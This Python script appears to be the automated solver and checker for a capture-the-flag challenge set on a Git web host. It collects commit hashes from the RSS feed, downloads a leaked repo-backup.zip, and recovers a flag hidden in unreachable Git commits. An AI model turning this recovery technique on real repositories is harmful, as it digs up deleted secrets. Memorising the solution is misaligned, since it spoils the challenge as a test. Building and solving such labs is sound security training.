#!/usr/bin/env python3

import json
import tempfile
import re
import subprocess
import sys
import zipfile
from io import BytesIO
from pathlib import Path
from urllib.parse import urljoin
from xml.etree import ElementTree

import requests


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")
UNREACHABLE_COMMIT_RE = re.compile(r"unreachable commit ([0-9a-f]{40})")
COMMIT_HASH_RE = re.compile(r"/commit/([0-9a-f]{40})")
ZIP_LINK_RE = re.compile(r'href="([^"]*repo-backup\.zip[^"]*)"')
HIDDEN_ARTIFACT_NAMES = ("secret.xtt", "secret.txt", "repo-backup.zip")


def run_git(repo_dir: str, *args: str) -> str:
    completed = subprocess.run(
        ["git", "-C", repo_dir, *args],
        check=True,
        capture_output=True,
        text=True,
    )
    return completed.stdout


def fetch_repo_page(repo_url: str) -> None:
    response = requests.get(repo_url, timeout=10)
    response.raise_for_status()
    body = response.text
    assert "Tiny Blog" in body, "repository page did not load expected content"


def assert_hidden_artifacts_not_exposed(repo_url: str) -> None:
    for artifact_name in HIDDEN_ARTIFACT_NAMES:
        artifact_url = f"{repo_url.rstrip('/')}/raw/branch/main/{artifact_name}"
        response = requests.get(artifact_url, timeout=10)
        assert response.status_code >= 400, f"{artifact_name} is directly accessible on main"
        assert not FLAG_RE.search(response.text), f"flag is exposed via raw {artifact_name} on main"


def assert_hidden_artifacts_not_exposed_in_commits(repo_url: str, commit_ids: list[str]) -> None:
    for commit_id in commit_ids:
        for artifact_name in ("secret.xtt", "secret.txt"):
            artifact_url = f"{repo_url.rstrip('/')}/raw/commit/{commit_id}/{artifact_name}"
            response = requests.get(artifact_url, timeout=10)
            assert response.status_code >= 400, f"{artifact_name} is directly accessible in commit {commit_id}"
            assert not FLAG_RE.search(response.text), f"flag is exposed via raw {artifact_name} in commit {commit_id}"


def fetch_rss_commit_ids(repo_url: str) -> list[str]:
    rss_url = f"{repo_url.rstrip('/')}.rss"
    response = requests.get(rss_url, timeout=10)
    response.raise_for_status()

    commit_ids: list[str] = []
    try:
        root = ElementTree.fromstring(response.text)
        for element in root.iter():
            if element.text:
                for commit_id in COMMIT_HASH_RE.findall(element.text):
                    if commit_id not in commit_ids:
                        commit_ids.append(commit_id)
            for value in element.attrib.values():
                for commit_id in COMMIT_HASH_RE.findall(value):
                    if commit_id not in commit_ids:
                        commit_ids.append(commit_id)
    except ElementTree.ParseError:
        pass

    if not commit_ids:
        for commit_id in COMMIT_HASH_RE.findall(response.text):
            if commit_id not in commit_ids:
                commit_ids.append(commit_id)

    assert commit_ids, "no commit hashes found in repository RSS feed"
    return commit_ids


def download_backup_zip(repo_url: str, commit_ids: list[str]) -> bytes:
    for commit_id in commit_ids:
        raw_url = f"{repo_url.rstrip('/')}/raw/commit/{commit_id}/repo-backup.zip"
        response = requests.get(raw_url, timeout=10)
        if response.ok and response.content.startswith(b"PK"):
            return response.content

        commit_url = f"{repo_url.rstrip('/')}/commit/{commit_id}"
        commit_response = requests.get(commit_url, timeout=10)
        if not commit_response.ok:
            continue

        for href in ZIP_LINK_RE.findall(commit_response.text):
            zip_url = urljoin(commit_url, href.replace("&amp;", "&"))
            zip_response = requests.get(zip_url, timeout=10)
            if zip_response.ok and zip_response.content.startswith(b"PK"):
                return zip_response.content

    raise AssertionError("repo-backup.zip could not be downloaded from RSS-discovered commits")


def extract_backup_repo(zip_bytes: bytes) -> tempfile.TemporaryDirectory[str]:
    temp_dir = tempfile.TemporaryDirectory()
    with zipfile.ZipFile(BytesIO(zip_bytes)) as archive:
        archive.extractall(temp_dir.name)
    return temp_dir


def find_backup_repo_dir(extract_root: str) -> str:
    root = Path(extract_root)
    if (root / ".git").is_dir():
        return str(root)

    for child in root.iterdir():
        if child.is_dir() and (child / ".git").is_dir():
            return str(child)

    raise AssertionError("unzipped backup archive did not contain a git repository")


def find_flag(repo_dir: str) -> str:
    fsck_output = run_git(repo_dir, "fsck", "--lost-found", "--no-reflogs", "--unreachable")
    commit_ids = UNREACHABLE_COMMIT_RE.findall(fsck_output)
    assert commit_ids, "no unreachable commits found"

    for commit_id in commit_ids:
        result = subprocess.run(
            ["git", "-C", repo_dir, "grep", "-a", "-h", "-E", FLAG_RE.pattern, commit_id],
            capture_output=True,
            text=True,
        )
        if result.returncode not in (0, 1):
            raise subprocess.CalledProcessError(result.returncode, result.args, result.stdout, result.stderr)
        for line in result.stdout.splitlines():
            match = FLAG_RE.search(line)
            if match:
                return match.group(0)

    raise AssertionError("flag not found in unreachable commits")


def main() -> int:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    with config_path.open("r", encoding="utf-8") as handle:
        config = json.load(handle)

    try:
        fetch_repo_page(config["repo_url"])
        assert_hidden_artifacts_not_exposed(config["repo_url"])
        commit_ids = fetch_rss_commit_ids(config["repo_url"])
        assert_hidden_artifacts_not_exposed_in_commits(config["repo_url"], commit_ids)
        backup_zip = download_backup_zip(config["repo_url"], commit_ids)
        with extract_backup_repo(backup_zip) as temp_dir:
            backup_repo_dir = find_backup_repo_dir(temp_dir)
            flag = find_flag(backup_repo_dir)
        assert FLAG_RE.fullmatch(flag), "invalid flag format"
    except (requests.RequestException, ValueError, AssertionError, subprocess.CalledProcessError) as exc:
        print(exc, file=sys.stderr)
        return 1

    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
